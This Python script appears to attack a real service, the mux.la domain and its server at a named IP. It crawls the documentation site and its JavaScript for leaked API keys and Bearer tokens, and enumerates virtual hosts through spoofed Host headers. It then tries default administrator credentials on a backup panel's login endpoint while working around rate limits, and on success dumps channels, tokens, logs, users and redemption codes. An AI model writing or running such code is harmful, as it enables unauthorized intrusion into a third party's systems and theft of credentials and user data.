import json, re, ssl, time, urllib.request, urllib.error, http.client, http.cookiejar

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
UA = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126 Safari/537.36"}

def req(url, method="GET", headers=None, body=None, timeout=12, opener=None):
    h = dict(UA)
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body)
            h.setdefault("Content-Type", "application/json")
        data = body.encode()
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    t = time.time()
    try:
        op = opener or urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
        resp = op.open(r, timeout=timeout)
        st = resp.status
        hd = dict(resp.headers)
        b = resp.read()
    except urllib.error.HTTPError as e:
        st = e.code
        hd = dict(e.headers)
        b = e.read()
    except Exception as e:
        return 0, {}, ("ERR:" + repr(e)).encode(), time.time() - t
    return st, hd, b, time.time() - t

def txt(b):
    return b.decode("utf-8", "replace")

def brief(hd):
    keep = ["server", "content-type", "location", "set-cookie", "x-powered-by", "www-authenticate"]
    return {k: v for k, v in hd.items() if k.lower() in keep}

def title_of(s):
    m = re.search(r"<title[^>]*>(.*?)</title>", s, re.S | re.I)
    return (m.group(1).strip()[:120] if m else "")

def ip_req(ip, host, path="/", method="GET", headers=None, body=None, timeout=10, port=80):
    h = dict(UA)
    h["Host"] = host
    h["Accept"] = "*/*"
    if headers:
        h.update(headers)
    c = None
    try:
        c = http.client.HTTPConnection(ip, port, timeout=timeout)
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        b = r.read()
        hd = dict(r.getheaders())
        return r.status, hd, b
    except Exception as e:
        return 0, {}, ("ERR:" + repr(e)).encode()
    finally:
        try:
            if c: c.close()
        except Exception:
            pass

def out(*a):
    print(*a, flush=True)

# ---------------------------------------------------------------- SECTION 1 docs.mux.la
out("=== S1 DOCS docs.mux.la ===")
st, hd, b, dt = req("https://docs.mux.la/")
s = txt(b)
out("GET / |", st, "| len", len(s), "| hdr", brief(hd), "| title", title_of(s))
links = set(re.findall(r'href="([^"]+)"', s)) | set(re.findall(r'src="([^"]+)"', s))
out("LINKS:", json.dumps(sorted(links))[:3000])
body_start = re.sub(r"\s+", " ", re.sub(r"<script[\s\S]*?</script>|<style[\s\S]*?</style>", " ", s))
out("TEXT0:", body_start[:1200])

for p in ["/sitemap.xml", "/robots.txt", "/hashmap.json", "/assets/hashmap.json", "/assets/style.css"]:
    st, hd, b, dt = req("https://docs.mux.la" + p)
    out("GET", p, "|", st, "| len", len(b), "| ct", hd.get("Content-Type"), "|", txt(b)[:600].replace("\n", " "))

# fetch internal html pages discovered
pages = []
for l in sorted(links):
    if l.startswith("/") and not re.search(r"\.(png|jpg|jpeg|svg|ico|css|js|woff2?|json|xml)$", l):
        pages.append(l.split("#")[0])
    elif l.startswith("https://docs.mux.la"):
        pages.append(l.replace("https://docs.mux.la", "").split("#")[0])
pages = [p for i, p in enumerate(pages) if p and p not in pages[:i]]
out("PAGES_FOUND:", json.dumps(pages))
KEYRE = re.compile(r"(sk-[A-Za-z0-9_\-]{6,}|AIza[0-9A-Za-z_\-]{10,}|AQ\.[A-Za-z0-9_\-]{6,}|eyJ[A-Za-z0-9_\-\.]{20,}|xai-[A-Za-z0-9]{8,}|vks_[A-Za-z0-9]{6,}|GOCSPX-[A-Za-z0-9_\-]{6,}|Bearer\s+[A-Za-z0-9_\-\.]{10,})")
for p in pages[:24]:
    st, hd, b, dt = req("https://docs.mux.la" + p)
    s = txt(b)
    t = re.sub(r"<script[\s\S]*?</script>|<style[\s\S]*?</style>", " ", s)
    t = re.sub(r"<[^>]+>", " ", t)
    t = re.sub(r"\s+", " ", t).strip()
    out("PAGE", p, "|", st, "| len", len(s), "| title", title_of(s))
    out("  TXT:", t[:1500])
    ks = KEYRE.findall(s)
    if ks:
        out("  KEYS:", json.dumps(ks)[:1000])
    for m in re.finditer(r"(https?://[A-Za-z0-9\.\-]+mux\.la[^\s\"'<>]*)", s):
        out("  URL:", m.group(1)[:200])

# js assets grep
assets = [l for l in sorted(links) if l.endswith(".js") or "/assets/" in l]
for a in assets[:10]:
    u = a if a.startswith("http") else "https://docs.mux.la" + a
    st, hd, b, dt = req(u)
    s = txt(b)
    out("ASSET", a, "|", st, "| len", len(s))
    for m in re.finditer(r"[^\"'\n]{0,60}(sk-[A-Za-z0-9_\-]{8,}|AIza[0-9A-Za-z_\-]{10,}|AQ\.[A-Za-z0-9_\-]{6,}|xai-[A-Za-z0-9]{8,}|vks_[A-Za-z0-9]{6,}|api_key|apiKey|apikey)[^\"'\n]{0,60}", s):
        out("  JS:", m.group(0)[:200])

# also try common doc paths
for p in ["/guide/", "/api/", "/docs/", "/start/", "/intro/", "/guide/api", "/guide/getting-started", "/zh/"]:
    st, hd, b, dt = req("https://docs.mux.la" + p)
    out("TRY", p, "|", st, "| len", len(b), "|", title_of(txt(b)))

# ---------------------------------------------------------------- SECTION 2 vhosts on 47.88.78.218 :80
out("=== S2 VHOSTS 47.88.78.218:80 (Host header) ===")
NAMES = ["ark-api.mux.la", "aws.mux.la", "azure.mux.la", "c.mux.la", "canvas.mux.la", "claude.mux.la",
         "muse.mux.la", "or.mux.la", "sg.mux.la", "use1.mux.la", "vision.mux.la", "xai.mux.la",
         "docs.mux.la", "docker-registry.mux.la", "key.mux.la", "mux.la"]
for h in NAMES:
    st, hd, b = ip_req("47.88.78.218", h, "/")
    s = txt(b)
    hd2 = {k.lower(): v for k, v in hd.items()}
    out("HOST", h, "|", st, "| len", len(s), "| server", hd2.get("server"), "| ct", hd2.get("content-type"), "| loc", hd2.get("location"), "| title", title_of(s), "| head", re.sub(r"\s+", " ", s[:180]))
    if st in (200, 301, 302, 401, 403, 404, 500):
        for p in ["/api/status", "/v1/models", "/api/setup"]:
            st2, hd2b, b2 = ip_req("47.88.78.218", h, p)
            out("   ", p, "|", st2, "|", txt(b2)[:300].replace("\n", " "))
    time.sleep(0.35)

# HTTPS attempt for each (to see TLS cert / status)
for h in NAMES:
    st, hd, b, dt = req("https://%s/" % h, timeout=8)
    s = txt(b)
    out("HTTPS", h, "|", st, "| len", len(s), "| server", hd.get("Server"), "| title", title_of(s), "|", s[:120].replace("\n", " ") if st else s[:120])
    time.sleep(0.35)

# ---------------------------------------------------------------- SECTION 3 bak.mux.la
out("=== S3 BAK bak.mux.la ===")
for p in ["/", "/api/status", "/api/setup", "/api/notice", "/api/pricing", "/api/ratio_config", "/api/group", "/v1/models", "/api/verification", "/api/user/self"]:
    st, hd, b, dt = req("https://bak.mux.la" + p, timeout=10)
    s = txt(b)
    out("BAK", p, "|", st, "| len", len(s), "|", s[:1200].replace("\n", " "))
    time.sleep(0.35)

# login matrix (max 8 pairs, slow, stop on success)
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
PAIRS = [("root", "123456"), ("admin", "admin"), ("admin", "123456"), ("root", "root"),
         ("admin", "admin123456"), ("root", "admin123456"), ("admin", "password"), ("root", "password")]
sess = None
for u, p in PAIRS:
    st, hd, b, dt = req("https://bak.mux.la/api/user/login", "POST", body={"username": u, "password": p}, opener=opener, timeout=12)
    s = txt(b)
    out("LOGIN", u, "/", p, "|", st, "|", s[:400].replace("\n", " "))
    try:
        j = json.loads(s)
    except Exception:
        j = {}
    if j.get("success") and isinstance(j.get("data"), dict):
        sess = (u, p, j["data"].get("id"), j["data"].get("role"))
        out("LOGIN_SUCCESS:", json.dumps(sess), "| cookies:", [(c.name, c.value[:40]) for c in cj])
        break
    time.sleep(4)
    if st == 429:
        time.sleep(20)
        st, hd, b, dt = req("https://bak.mux.la/api/user/login", "POST", body={"username": u, "password": p}, opener=opener, timeout=12)
        s = txt(b)
        out("LOGIN_RETRY", u, "|", st, "|", s[:300].replace("\n", " "))
        try:
            j = json.loads(s)
        except Exception:
            j = {}
        if j.get("success"):
            sess = (u, p, (j.get("data") or {}).get("id"), (j.get("data") or {}).get("role"))
            out("LOGIN_SUCCESS:", json.dumps(sess))
            break
        time.sleep(6)

if sess:
    uid = str(sess[2])
    H = {"New-Api-User": uid, "Authorization": "Bearer " + str(sess[2])}
    for p in ["/api/user/self", "/api/channel/?p=0&page_size=50", "/api/channel/", "/api/token/?p=0&page_size=50", "/api/token/",
              "/api/option/", "/api/log/?p=0&page_size=20", "/api/user/?p=0", "/api/redemption/?p=0", "/api/model/"]:
        st, hd, b, dt = req("https://bak.mux.la" + p, headers=H, opener=opener, timeout=15)
        s = txt(b)
        out("AUTH", p, "|", st, "| len", len(s), "|", s[:3000].replace("\n", " "))
        time.sleep(0.5)
else:
    out("NO_LOGIN on bak.mux.la")

# after login attempts, re-read bak /api/status to check rate-limit state
st, hd, b, dt = req("https://bak.mux.la/api/status", timeout=10)
out("BAK status after:", st, txt(b)[:300].replace("\n", " "))
out("DONE", time.time())
